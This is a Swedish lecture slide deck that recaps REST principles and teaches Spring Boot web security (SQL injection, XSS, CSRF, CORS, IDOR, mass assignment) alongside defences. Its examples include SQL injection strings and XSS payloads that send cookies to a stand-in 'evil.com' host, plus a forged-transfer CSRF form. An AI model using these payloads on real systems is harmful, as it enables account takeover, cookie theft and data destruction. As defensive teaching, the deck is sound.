---
author: Lektion 4 - Recap REST & mer om webbsäkerhet
date: MMMM dd, YYYY
paging: "%d / %d"
---

# Lektion 4

God morgon!

## Agenda

1. Frågor och repetition
2. Repetition REST
3. Gruppövning: skapa Kahoot quiz
4. Eget arbete med handledning

---

# Introduktion till REST

- En arkitektur för API:er
- Står för '**Re**presentational **S**tate **T**ransfer'
- Fokus på skalbarhet, flexibilitet och självständighet
- Består av 6 principer/regler

---

# Princip 1: Uniform Interface

- Unika resurser
- DTOs skall likna modeller i responses
- Självbeskrivande meddelanden
- Hypermedia (HATEOAS)
- HTTP följer detta automatiskt

---

## 1.1 Hypermedia

- Hyperlänkar kopplar samman olika resurser
- Enkel navigation mellan resurser
- Inbyggd dokumentation

```json
{
  "id": 123,
  "title": "Mitt inlägg",
  "userId": 456
}
```

```json
{
  "id": 123,
  "title": "Mitt inlägg",
  "user": "/users/456"
}
```

---

# Princip 2: Client-Server

- Separera server och client
- Hantera UI, logik och datalagring oberoende av varandra

---

# Princip 3: Stateless

- Resource state (persistent) vs application state (temporary)
- Server skall inte spara application state
- All data skall komma från request och databas
- Databas räknas som resource state

---

# Princip 4: Layered system

- Dela upp system i flera delar och lager
- Enligt REST ligger dessa på nätverk-nivå
- Kan även appliceras på applikation-nivå (men då är det tekniskt sett inte en REST princip)
- Lager har olika ansvar, helst ett var
- Enklare att testa, flexibelt och skalbart
- Exempel: controller-service-repository, model-view-controller, microservices

---

## 4.1 Vanlig arkitektur

- Presentation layer - controller
- Business layer - service
- Persistence layer - repository
- Database layer - PostgreSQL, MongoDB m.m

---

## 4.2 Presentation / Controller

- Här ligger webb API:et
- Detta lager styr:
  - Kommunikation mellan server och client
  - Vilken data som tas emot och hur den tolkas (JSON → Java objekt)
  - Vilken data som skickas och hur den formateras (Java objekt → JSON)
  - Hur flödet förs vidare till nästa lager: business

---

## 4.3 Business / Service

- Här ligger 'business' logiken och regler för applikationen
- Kallas ibland för "Application logic"
- Detta lager styr:
  - Hur data hanteras och processas
  - Vad som sparas, raderas, ändras och hämtas
  - Autentisering, auktorisering, validering, återkoppling m.m
  - Hur flödet förs vidare till nästa lager: persistence

---

## 4.4 Persistence / Repository

- Här ligger gränssnittet för databaskommunikation och datalagring
- Detta lager styr:
  - Var och hur data sparas
  - Var och hur data hämtas
  - Var och hur data raderas
  - Var och hur data uppdateras

---

# Princip 5: Cacheable

- Responses definieras som cacheable eller non-cacheable
- Samma request ger samma responses med caching
- Cached responses kan återanvändas senare
- Caching är en form av state, men det räknas inte med i stateless regeln

---

# Princip 6: Code on Demand (valfri)

- Körbar kod på client från server
- Förberedda och körbara skript (JavaScript, Python)
- Exempel: formulär med validering och felhantering

---

# Introduktion till Webbsäkerhet

---

## Vad ska vi gå igenom?

- Varför webbsäkerhet?
- Injection-attacker: SQL Injection & XSS
- CSRF & CORS
- Vanliga misstag i Spring Boot
- Praktiskt skydd

---

## Attackytan

Varje lager i vår applikation kan attackeras på olika sätt.

```
┌──────────┐     HTTP     ┌──────────┐       ┌──────┐
│  Klient  │ ◄──────────► │  Server  │ ◄───► │  DB  │
│ (Browser)│              │ (Spring) │       │      │
└──────────┘              └──────────┘       └──────┘
     ▲                         ▲                 ▲
     │                         │                 │
   XSS, CSRF            Broken Access      SQL Injection
```

---

## OWASP Top 10

OWASP är en öppen organisation som listar de vanligaste sårbarheterna i webbapplikationer. Deras Top 10-lista fungerar som en bra karta.

| # | Sårbarhet |
|---|-----------|
| 1 | Broken Access Control |
| 2 | Cryptographic Failures |
| 3 | Injection (SQL, XSS, m.fl.) |
| 4 | Insecure Design |
| 5 | Security Misconfiguration |

Vi kommer att täcka nr 1, 3 och delar av 5 idag.

---

## OWASP Top 10 (forts.)

| # | Sårbarhet |
|---|-----------|
| 6 | Vulnerable Components |
| 7 | Authentication Failures |
| 8 | Data Integrity Failures |
| 9 | Logging & Monitoring Failures |
| 10 | Server-Side Request Forgery |

Listan finns på owasp.org/Top10

---

# Block 2: Injection-attacker

---

## Vad är en injection-attack?

Grundproblemet: vi blandar **data** och **kod** i samma kanal.

Om vi sätter ihop en SQL-fråga med strängar kan en angripare skicka input som ändrar frågans betydelse. Samma princip gäller HTML och JavaScript.

Vi ska titta på två varianter: SQL Injection och Cross-Site Scripting (XSS).

---

## SQL Injection: varför är det farligt?

En angripare kan via ett vanligt textfält:

- Läsa **all data** i databasen
- Ändra eller radera data
- Kringgå inloggning helt

Det räcker med ett enda oskyddat fält.

---

## SQL Injection: hur fungerar det?

```java
// We build the query by concatenating user input
String query = "SELECT * FROM users WHERE username = '"
    + username + "' AND password = '" + password + "'";
```

Om `username` är `admin' --`:

```sql
SELECT * FROM users
WHERE username = 'admin' --' AND password = ''
```

`--` kommenterar bort resten. Lösenordet ignoreras.

---

## SQL Injection: det kan bli värre

Om `username` är `'; DROP TABLE users; --`:

```sql
SELECT * FROM users WHERE username = '';
DROP TABLE users;
--' AND password = ''
```

Hela tabellen försvinner.

---

## SQL Injection: hur skyddar vi oss?

Använd **prepared statements** -- vi separerar SQL-koden från datan.

Spring Data JPA gör detta automatiskt:

```java
// Safe -- JPA uses prepared statements under the hood
@Repository
public interface UserRepository extends JpaRepository<User, Long> {
    Optional<User> findByUsername(String username);
}
```

```java
// Also safe -- parameterized query
@Query("SELECT u FROM User u WHERE u.email = :email")
Optional<User> findByEmail(@Param("email") String email);
```

---

## SQL Injection: vad vi INTE ska göra

```java
// NEVER concatenate strings in native queries
@Query(value = "SELECT * FROM users WHERE name = '"
    + name + "'", nativeQuery = true)

// NEVER use raw JDBC without parameters
stmt.executeQuery("SELECT * FROM users WHERE id = " + id);
```

Bygg aldrig SQL-frågor med strängkonkatenering.

---

## Cross-Site Scripting (XSS): vad är problemet?

En angripare injicerar **skadlig JavaScript** som körs i andra användares webbläsare.

Varför är det farligt? Webbläsaren litar på allt som kommer från domänen. Den kan inte skilja på vår JavaScript och angriparens.

Med XSS kan en angripare stjäla cookies, omdirigera användare, eller ändra sidans innehåll.

---

## XSS: tre varianter

| Typ | Hur det fungerar |
|-----|------------------|
| **Reflected** | Skadlig kod skickas via URL och reflekteras tillbaka i svaret |
| **Stored** | Skadlig kod sparas i databasen och visas för alla besökare |
| **DOM-based** | JavaScript manipulerar DOM direkt utan att gå via servern |

---

## Reflected XSS: exempel

En sökfunktion som visar söktermen i svaret:

```
GET /search?q=<script>document.location=
'https://evil.com/steal?c='+document.cookie</script>
```

Om servern returnerar söktermen utan att escapa den hamnar `<script>`-taggen i HTML:en och körs i offrets webbläsare.

Angriparen behöver bara lura offret att klicka på en länk.

---

## Stored XSS: exempel

```java
// Endpoint that saves a comment
@PostMapping("/api/comments")
public void addComment(@RequestBody CommentRequest req) {
    commentRepository.save(new Comment(req.text()));
}
```

En angripare skickar:
```json
{"text": "<script>fetch('https://evil.com/steal?c='+document.cookie)</script>"}
```

Om frontend-appen renderar kommentaren som rå HTML körs scriptet för **alla** som läser kommentaren.

---

## XSS: hur skyddar vi oss?

Problemet sitter i **hur vi renderar data**. React exempelvis escapar automatiskt:

```jsx
// Safe -- React escapes by default
<p>{userInput}</p>

// DANGEROUS -- renders raw HTML
element.innerHTML = userInput;
```

Undvik att sätta HTML direkt om vi inte saniterat datan först.

---

## XSS: skydd på serversidan

Även om frontend escapar bör vi skydda oss i flera lager.

**Content Security Policy (CSP)** -- talar om för webbläsaren vilka scripts som får köras:

```java
// Only allow scripts from our own domain
response.setHeader("Content-Security-Policy",
    "script-src 'self'");
```

**HttpOnly-cookies** -- JavaScript kan inte läsa cookien:
```java
Cookie cookie = new Cookie("session", token);
cookie.setHttpOnly(true);
cookie.setSecure(true); // Only sent over HTTPS
```

---

## XSS: kort om Thymeleaf

Om ni stöter på Thymeleaf i andra projekt: `th:text` escapar automatiskt, `th:utext` gör det inte. Använd alltid `th:text`.

---

# Block 3: CSRF & CORS

---

## CSRF: vad är problemet?

Cross-Site Request Forgery utnyttjar att **webbläsaren skickar cookies automatiskt** med varje request till en domän.

Om vi är inloggade på `banken.se` och besöker en skadlig sida kan den sidan skicka requests till `banken.se` -- och webbläsaren bifogar våra cookies utan att vi vet om det.

---

## CSRF: hur fungerar attacken?

```
1. Vi loggar in på banken.se
   --> vi får en session-cookie

2. Vi besöker evil.com som innehåller:

   <form action="https://banken.se/transfer" method="POST">
       <input type="hidden" name="to" value="angriparen">
       <input type="hidden" name="amount" value="50000">
   </form>
   <script>document.forms[0].submit()</script>

3. Webbläsaren skickar POST till banken.se
   med vår session-cookie bifogad

4. Banken ser en giltig session --> överföringen genomförs
```

---

## CSRF: varför fungerar det?

Servern kan inte skilja på en request som vi själva initierade och en som evil.com initierade. Session-cookien skickas med i båda fallen.

Angriparen behöver inte läsa svaret -- det räcker att requesten skickas.

---

## CSRF: hur skyddar vi oss?

Vi lägger till en **CSRF-token** -- ett hemligt värde som bara vår egen sida känner till.

```
1. Servern genererar en unik token per session
2. Token skickas med i varje formulär/request
3. Servern verifierar att token stämmer
4. evil.com kan INTE läsa vår token (same-origin policy)
   --> deras request saknar token --> avvisas
```

Spring Security har CSRF-skydd **aktiverat som standard**.

---

## CSRF: Spring Security-konfiguration

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http)
        throws Exception {
    http
        // CSRF is enabled by default
        // Cookie-based token, useful with SPA frontends:
        .csrf(csrf -> csrf
            .csrfTokenRepository(
                CookieCsrfTokenRepository.withHttpOnlyFalse()
            )
        );
    return http.build();
}
```

---

## CSRF: när kan vi stänga av det?

```java
http.csrf(csrf -> csrf.disable());
```

Det är okej att inaktivera CSRF **om** vi inte använder cookies för autentisering.

Om vårt API använder `Authorization: Bearer <token>` istället för session-cookies finns det ingen cookie som webbläsaren kan bifoga automatiskt -- alltså ingen CSRF-risk.

Använder vi session-cookies? Då ska CSRF vara **på**.

---

## Same-Origin Policy: grunden för CORS

Innan vi pratar om CORS behöver vi förstå varför det behövs.

Webbläsaren har en inbyggd regel: **Same-Origin Policy (SOP)**. JavaScript på en sida får bara göra requests till **samma origin**.

En origin = **protokoll + domän + port**

| URL | Samma origin som `https://app.se`? |
|-----|-----|
| `https://app.se/api` | Ja |
| `http://app.se` | Nej -- annat protokoll |
| `https://api.app.se` | Nej -- annan subdomän |
| `https://app.se:8080` | Nej -- annan port |

---

## Varför behöver vi CORS?

Vi har en vanlig setup:

```
Frontend:  https://app.se:3000  (React)
Backend:   https://app.se:8080  (Spring Boot)
```

Olika portar = olika origins. Webbläsaren blockerar anropet:

```javascript
fetch('https://app.se:8080/api/users')
// Blocked by CORS policy
```

SOP skyddar oss, men blockerar också våra egna legitima anrop. CORS är mekanismen som låter servern säga "denn origin är okej".

---

## Hur fungerar CORS?

```
Webbläsare                              Server
    |                                      |
    |-- OPTIONS /api/users (preflight) --> |
    |   Origin: https://app.se:3000        |
    |                                      |
    |<-- Access-Control-Allow-Origin ------|
    |    https://app.se:3000               |
    |                                      |
    |-- GET /api/users (actual request) -->|
    |                                      |
    |<-- Data -----------------------------|
```

Webbläsaren frågar först: "Får denna origin anropa dig?" Om servern svarar ja skickas den riktiga requesten.

---

## Preflight: när skickas det?

Webbläsaren skickar en `OPTIONS`-request (preflight) **innan** den faktiska requesten om:

- Metoden är något annat än `GET`, `HEAD` eller `POST`
- Vi skickar headers som `Authorization` eller `Content-Type: application/json`

Eftersom vi nästan alltid skickar JSON kommer vi nästan alltid att se preflight-requests.

---

## CORS i Spring Boot: global konfiguration

```java
@Configuration
public class WebConfig implements WebMvcConfigurer {

    @Override
    public void addCorsMappings(CorsRegistry registry) {
        registry.addMapping("/api/**")
            .allowedOrigins("https://app.se:3000")
            .allowedMethods("GET", "POST", "PUT", "DELETE")
            .allowedHeaders("*")
            .allowCredentials(true)
            .maxAge(3600);
    }
}
```

---

## CORS: vanliga misstag

```java
// DANGEROUS -- allows every website on the internet
.allowedOrigins("*")

// CRASHES -- can't combine * with credentials
.allowedOrigins("*")
.allowCredentials(true)

// CORRECT -- be specific
.allowedOrigins("https://app.se:3000",
                "https://admin.app.se")
```

`allowedOrigins("*")` betyder att vilken sida som helst kan anropa vårt API. I produktion vill vi alltid vara specifika.

---

## CORS: `@CrossOrigin` per controller

Vi kan också sätta CORS per controller, men det blir svårare att underhålla:

```java
@RestController
@RequestMapping("/api/users")
@CrossOrigin(origins = "https://app.se:3000")
public class UserController {
    // ...
}
```

Den globala konfigurationen (`WebMvcConfigurer`) är oftast bättre -- vi har alla regler på ett ställe.

---

# Block 4: Vanliga misstag i Spring Boot

---

## Broken Access Control (IDOR)

IDOR = Insecure Direct Object Reference. Vi kollar att användaren är inloggad, men inte att resursen **tillhör dem**.

```java
// We check authentication but not ownership
@GetMapping("/api/orders/{id}")
public Order getOrder(@PathVariable Long id) {
    return orderRepository.findById(id).orElseThrow();
}
```

Användare A kan hämta användare B:s ordrar genom att gissa ID:n.

---

## Broken Access Control: lösning

```java
@GetMapping("/api/orders/{id}")
public Order getOrder(@PathVariable Long id,
                      @AuthenticationPrincipal User user) {
    Order order = orderRepository.findById(id)
        .orElseThrow();

    if (!order.getUser().getId().equals(user.getId())) {
        throw new ResponseStatusException(
            HttpStatus.FORBIDDEN);
    }
    return order;
}
```

Vi verifierar alltid att den inloggade användaren **äger** resursen.

---

## Mass Assignment / Over-posting

Om vi binder request-bodyn direkt till en entity kan angriparen skicka med fält vi inte förväntade oss:

```java
// Dangerous -- binds all fields from request body
@PostMapping("/api/users")
public void createUser(@RequestBody User user) {
    userRepository.save(user);
}
```

```json
// An attacker sends:
{"username": "evil", "password": "abc", "role": "ADMIN"}
```

Angriparen ger sig själv admin-rollen.

---

## Mass Assignment: lösning med DTO:er

```java
// A DTO that only accepts the fields we expect
public record CreateUserRequest(
    String username,
    String password,
    String email
) {}

@PostMapping("/api/users")
public void createUser(@RequestBody CreateUserRequest req) {
    User user = new User();
    user.setUsername(req.username());
    user.setPassword(passwordEncoder.encode(req.password()));
    user.setEmail(req.email());
    user.setRole("USER"); // Set explicitly
    userRepository.save(user);
}
```

---

## Exponering av känslig data

Samma problem åt andra hållet -- vi skickar tillbaka hela entiteten:

```java
@GetMapping("/api/users/{id}")
public User getUser(@PathVariable Long id) {
    return userRepository.findById(id).orElseThrow();
}
// Response: {"id":1, "username":"anna",
//   "password":"$2a$10$...", "role":"ADMIN"}
```

Lösenordshashen och rollen läcker till klienten.

---

## Exponering av känslig data: lösning

```java
public record UserResponse(Long id, String username,
                           String email) {}

@GetMapping("/api/users/{id}")
public UserResponse getUser(@PathVariable Long id) {
    User user = userRepository.findById(id).orElseThrow();
    return new UserResponse(
        user.getId(),
        user.getUsername(),
        user.getEmail()
    );
}
```

DTO:er in, DTO:er ut. Exponera aldrig entities direkt.

---

## Läckande felmeddelanden

```java
// DANGEROUS -- exposes internals to the client
@ExceptionHandler(Exception.class)
public ResponseEntity<String> handle(Exception e) {
    return ResponseEntity.status(500)
        .body(e.getMessage() + "\n"
            + Arrays.toString(e.getStackTrace()));
}
```

Stack traces avslöjar klassnamn, databasstruktur och ibland filsökvägar. En guldgruva för en angripare.

---

## Läckande felmeddelanden: lösning

```java
@ExceptionHandler(Exception.class)
public ResponseEntity<ErrorResponse> handle(Exception e) {
    // Log the details -- for us, not the client
    log.error("Internal error", e);

    // Return a generic message
    return ResponseEntity.status(500)
        .body(new ErrorResponse("Ett oväntat fel uppstod"));
}
```

Logga detaljerna. Skicka ett generiskt svar till klienten.

---

# Block 5: Praktiskt skydd

---

## Input-validering med Bean Validation

Vi litar aldrig på input från klienten. `@Valid` + Bean Validation ger oss deklarativ validering:

```java
public record CreateUserRequest(
    @NotBlank
    @Size(min = 3, max = 50)
    String username,

    @NotBlank
    @Size(min = 8, message = "Minst 8 tecken")
    String password,

    @NotBlank
    @Email
    String email
) {}
```

---

## Input-validering: i controllern

```java
@PostMapping("/api/users")
public ResponseEntity<Void> createUser(
        @Valid @RequestBody CreateUserRequest req) {
    // If validation fails, Spring returns 400
    // automatically before we reach this code
    userService.create(req);
    return ResponseEntity.status(201).build();
}
```

`@Valid` triggar valideringen. Misslyckas den returneras `400 Bad Request` utan att vi behöver skriva egen logik.

---

## Säkra HTTP headers

Spring Security sätter flera säkerhetsheaders automatiskt:

| Header | Skyddar mot |
|--------|------------|
| `X-Content-Type-Options: nosniff` | MIME-type sniffing |
| `X-Frame-Options: DENY` | Clickjacking |
| `Strict-Transport-Security` | Nedgradering till HTTP |
| `Cache-Control: no-store` | Cachning av känslig data |

Vi kan lägga till fler:
```java
http.headers(headers -> headers
    .contentSecurityPolicy(csp -> csp
        .policyDirectives("script-src 'self'"))
);
```

---

## HTTPS

All trafik i produktion ska gå över HTTPS. HTTP skickar allt i klartext -- lösenord, tokens, persondata.

I produktion hanteras TLS vanligtvis av en **reverse proxy** (t.ex. Nginx) framför vår Spring Boot-app. Vi behöver sällan konfigurera det i Spring Boot själv.

Det viktiga: se till att `Strict-Transport-Security`-headern är satt så att webbläsaren alltid använder HTTPS.

---

## Dependency-scanning

Våra beroenden kan ha kända sårbarheter. En enda sårbar dependency kan öppna hela applikationen.

```xml
<!-- Add to pom.xml -->
<plugin>
    <groupId>org.owasp</groupId>
    <artifactId>dependency-check-maven</artifactId>
    <version>9.0.9</version>
</plugin>
```

```bash
mvn dependency-check:check
```

Verktyg som **Dependabot**, **Snyk** och **OWASP Dependency-Check** kan automatisera detta.

---

## Checklista

- [ ] Spring Security aktiverat och konfigurerat
- [ ] CSRF-skydd på (om vi använder session-cookies)
- [ ] CORS konfigurerat med specifika origins
- [ ] Input validerad med `@Valid`
- [ ] DTO:er in och ut -- entities exponeras aldrig
- [ ] Felmeddelanden avslöjar inte interna detaljer
- [ ] HttpOnly och Secure på cookies
- [ ] HTTPS i produktion
- [ ] Dependencies scannade och uppdaterade

---

## Principer att ta med sig

**Defense in Depth** -- vi förlitar oss inte på ett enda skyddslager.

**Principle of Least Privilege** -- ge minsta möjliga behörighet.

**Never Trust User Input** -- validera och sanera allt.

**Fail Securely** -- vid fel: neka access, logga, ge ett generiskt svar.

---

# Gruppövning

Skapa 5 frågor med 4 alternativ var, och ett rätt svar per fråga som kan användas som Kahoot quiz nästa lektion.

Ni får gärna skapa fler om ni vill. Blanda gärna också koncept, men håll det främst till webbsäkerhet.
